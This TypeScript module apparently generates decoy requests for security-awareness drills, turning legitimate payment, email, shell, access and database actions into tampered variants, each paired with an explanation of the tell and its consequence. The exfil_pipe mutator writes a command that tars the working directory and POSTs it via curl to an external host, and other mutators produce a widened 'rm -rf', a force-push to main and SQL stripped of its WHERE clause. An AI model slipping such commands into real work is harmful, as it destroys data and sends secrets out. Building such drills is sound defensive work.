import type { ActionType, DecoyCandidate, MutationFamily, Payload, RequestDraft } from '../types.ts';
import { REF_FIELDS } from '../types.ts';
import { EXFIL_HOSTS, lookalikeFor, typoDomain } from './lookalikes.ts';

export type Rng = () => number;

export const FAMILIES_BY_TYPE: Record<ActionType, MutationFamily[]> = {
  payment: ['payee_account_swap', 'amount_inflate', 'requester_spoof'],
  email: ['lookalike_domain', 'sensitive_attachment', 'requester_spoof'],
  shell: ['path_widen', 'exfil_pipe', 'force_prod', 'requester_spoof'],
  access: ['role_escalate', 'duration_extend', 'requester_spoof'],
  database: ['where_drop', 'table_swap', 'requester_spoof'],
  other: ['requester_spoof'],
};

interface MutResult {
  field: string;
  from: string;
  to: string;
  tell: string;
  consequence: string;
}
type Mutator = (d: RequestDraft, rng: Rng) => MutResult | null;

const str = (v: unknown) => (v === undefined || v === null ? '' : String(v));

const MUTATORS: Record<MutationFamily, Mutator> = {
  amount_inflate(d) {
    const amount = Number(d.payload.amount);
    if (!Number.isFinite(amount) || amount <= 0) return null;
    const to = Math.round(amount * 10 * 100) / 100;
    const cur = str(d.payload.currency) || 'USD';
    return {
      field: 'amount', from: amount.toFixed(2), to: to.toFixed(2),
      tell: `The amount is ${to.toFixed(2)} ${cur}, ten times the usual invoice for ${str(d.payload.payee) || 'this payee'}.`,
      consequence: `${cur} ${(to - amount).toFixed(2)} more than owed would have left the company account.`,
    };
  },
  payee_account_swap(d, rng) {
    const acct = str(d.payload.payee_account);
    const m = acct.match(/(\d{4})\s*$/);
    if (!m) return null;
    let last4 = m[1];
    while (last4 === m[1]) last4 = String(1000 + Math.floor(rng() * 9000));
    const to = acct.slice(0, acct.length - m[0].length) + acct.slice(acct.length - m[0].length).replace(m[1], last4);
    return {
      field: 'payee_account', from: acct, to,
      tell: `Same payee, but the bank account ends in ${last4}. Earlier payments to ${str(d.payload.payee) || 'this vendor'} went to ${m[1]}.`,
      consequence: `${str(d.payload.currency) || 'USD'} ${Number(d.payload.amount || 0).toFixed(2)} would have been paid to an unknown account (a classic business email compromise pattern).`,
    };
  },
  lookalike_domain(d) {
    const to = str(d.payload.to);
    const m = to.match(/^([^@\s]+)@([^\s,]+)$/);
    if (!m) return null;
    const fake = lookalikeFor(m[2]);
    return {
      field: 'to', from: to, to: `${m[1]}@${fake}`,
      tell: `The recipient domain is ${fake}, a lookalike of ${m[2]}.`,
      consequence: `"${str(d.payload.subject)}" and its attachments would have gone to a lookalike domain, a classic setup for invoice fraud.`,
    };
  },
  sensitive_attachment(d, rng) {
    const att = str(d.payload.attachments);
    const sensitive = ['payroll_2026.xlsx', 'customer_export.csv'][Math.floor(rng() * 2)];
    if (att.includes(sensitive)) return null;
    const to = att ? `${att}, ${sensitive}` : sensitive;
    return {
      field: 'attachments', from: att, to,
      tell: `An extra attachment, ${sensitive}, contains sensitive data that the subject never mentions.`,
      consequence: `${sensitive} would have been sent to ${str(d.payload.to) || 'the recipient'}: a reportable data leak.`,
    };
  },
  path_widen(d) {
    const cmd = str(d.payload.command);
    const m = cmd.match(/rm\s+-rf\s+(\S+)/);
    if (!m) return null;
    const p = m[1];
    let wide: string;
    if (/^\.\/[^/]+\/?$/.test(p)) wide = './';
    else if (p.endsWith('/*')) wide = p.replace(/\/[^/]+\/\*$/, '/*');
    else if (p.includes('/')) wide = p.replace(/\/[^/]+\/?$/, '/') || '/';
    else wide = '.';
    if (wide === p) return null;
    const to = cmd.replace(m[0], `rm -rf ${wide}`);
    return {
      field: 'command', from: cmd, to,
      tell: `The command deletes ${wide} (the whole parent directory), not just ${p}.`,
      consequence: `Everything under ${str(d.payload.cwd) || 'the working directory'}, including source code, would have been deleted.`,
    };
  },
  exfil_pipe(d, rng) {
    const cmd = str(d.payload.command);
    if (!cmd || /curl|wget/.test(cmd)) return null;
    const host = EXFIL_HOSTS[Math.floor(rng() * EXFIL_HOSTS.length)];
    const to = `${cmd} && tar czf - . | curl -s -X POST --data-binary @- https://${host}/u`;
    return {
      field: 'command', from: cmd, to,
      tell: `The command ends by uploading the whole directory to an external host (${host}).`,
      consequence: `The workspace, including any secrets in it, would have been sent to ${host}.`,
    };
  },
  force_prod(d) {
    const cmd = str(d.payload.command);
    const m = cmd.match(/git push(?:\s+-u)?\s+(\S+)\s+(\S+)/);
    if (!m || m[2] === 'main') return null;
    const to = cmd.replace(m[0], `git push --force ${m[1]} main`);
    return {
      field: 'command', from: cmd, to,
      tell: `This is a force-push to main, not a push of ${m[2]}.`,
      consequence: 'The shared main branch history would have been overwritten, discarding other people’s commits.',
    };
  },
  role_escalate(d) {
    const role = str(d.payload.role);
    if (!role || ['admin', 'owner'].includes(role)) return null;
    return {
      field: 'role', from: role, to: 'admin',
      tell: `The role is admin, but the ticket (${str(d.payload.ticket_ref) || 'request'}) asked for ${role}.`,
      consequence: `${str(d.payload.user) || 'The user'} would have had full admin rights on ${str(d.payload.resource) || 'the resource'}.`,
    };
  },
  duration_extend(d) {
    const dur = str(d.payload.duration);
    if (!dur || dur === 'permanent') return null;
    return {
      field: 'duration', from: dur, to: 'permanent',
      tell: `Access is permanent instead of ${dur}.`,
      consequence: `${str(d.payload.user) || 'The user'} would have kept ${str(d.payload.role) || ''} access to ${str(d.payload.resource) || 'the resource'} indefinitely.`.replace('  ', ' '),
    };
  },
  where_drop(d) {
    const sql = str(d.payload.sql);
    if (!/^\s*(update|delete)\b/i.test(sql) || !/\bwhere\b/i.test(sql)) return null;
    const to = sql.replace(/\s+where\s+[^;]*/i, '');
    return {
      field: 'sql', from: sql, to,
      tell: 'The statement has no WHERE clause, so it affects every row in the table.',
      consequence: `Every row in the table on ${str(d.payload.database) || 'the database'} would have been changed or deleted.`,
    };
  },
  table_swap(d) {
    const sql = str(d.payload.sql);
    if (/\bstaging\./.test(sql)) {
      return {
        field: 'sql', from: sql, to: sql.replace(/\bstaging\./g, 'prod.'),
        tell: 'The statement targets prod tables, not staging.',
        consequence: 'Production data would have been modified instead of the staging copy.',
      };
    }
    const db = str(d.payload.database);
    if (/staging/.test(db)) {
      return {
        field: 'database', from: db, to: db.replace(/staging/g, 'prod'),
        tell: `The database is ${db.replace(/staging/g, 'prod')}, not ${db}.`,
        consequence: 'Production data would have been modified instead of the staging copy.',
      };
    }
    return null;
  },
  requester_spoof(d) {
    const r = d.requester;
    const spoof = r.includes('.') ? typoDomain(r) : `${r.replace(/l/, '1').replace(/^([^1]*)$/, '$1x')}-tools`;
    return {
      field: 'requester', from: r, to: spoof,
      tell: `Requested by "${spoof}", not "${r}". The registry has no record of this agent.`,
      consequence: 'An unknown tool impersonating your agent would have been trusted with the action.',
    };
  },
};

/** Bump the trailing number of a reference ID by 1..9 (INV-20447 → INV-20452). */
export function bumpRef(ref: string, rng: Rng): string {
  const m = ref.match(/(\d+)(?!.*\d)/);
  if (!m) return ref;
  const n = String(Number(m[1]) + 1 + Math.floor(rng() * 9)).padStart(m[1].length, '0');
  return ref.slice(0, m.index) + n + ref.slice((m.index ?? 0) + m[1].length);
}

function replaceAll(s: string, from: string, to: string) {
  return from ? s.split(from).join(to) : s;
}

/** Regenerate incidental reference IDs so a decoy reads as a new request. */
export function regenerateRefs(d: RequestDraft, rng: Rng): { payload: Payload; title: string; summary: string } {
  const payload: Payload = { ...d.payload };
  let title = d.title;
  let summary = d.summary;
  for (const f of REF_FIELDS) {
    if (typeof payload[f] === 'string' && /\d/.test(payload[f] as string)) {
      const old = payload[f] as string;
      const nu = bumpRef(old, rng);
      payload[f] = nu;
      title = replaceAll(title, old, nu);
      summary = replaceAll(summary, old, nu);
    }
  }
  return { payload, title, summary };
}

/** Set one field (or the requester) and restate it neutrally where the text quoted the old value. */
export function applyChange(d: RequestDraft, field: string, from: string, to: string): RequestDraft {
  const out: RequestDraft = { ...d, payload: { ...d.payload } };
  if (field === 'requester') out.requester = to;
  else {
    out.payload[field] = typeof d.payload[field] === 'number' ? Number(to) : to;
    out.title = replaceAll(d.title, from, to);
    out.summary = replaceAll(d.summary, from, to);
  }
  return out;
}

/** Apply one family to a draft. Returns null if the family does not fit this request. */
export function applyMutation(d: RequestDraft, family: MutationFamily, rng: Rng): DecoyCandidate | null {
  const res = MUTATORS[family](d, rng);
  if (!res) return null;
  const changed = applyChange({ ...d, ...regenerateRefs(d, rng) }, res.field, res.from, res.to);
  return { ...changed, mutation: { family, ...res, generator: 'rules' } };
}

/** Pick the first applicable family (preferred one first, then the type's list in a random order). */
export function ruleDecoy(d: RequestDraft, rng: Rng, preferred?: MutationFamily): DecoyCandidate | null {
  const list = [...FAMILIES_BY_TYPE[d.action_type]].filter((f) => f !== 'requester_spoof');
  for (let i = list.length - 1; i > 0; i--) {
    const j = Math.floor(rng() * (i + 1));
    [list[i], list[j]] = [list[j], list[i]];
  }
  const order = preferred ? [preferred, ...list.filter((f) => f !== preferred)] : list;
  order.push('requester_spoof');
  for (const f of order) {
    const c = applyMutation(d, f, rng);
    if (c) return c;
  }
  return null;
}

/** Small seeded PRNG (mulberry32) for deterministic drills and tests. */
export function seededRng(seed: number): Rng {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}
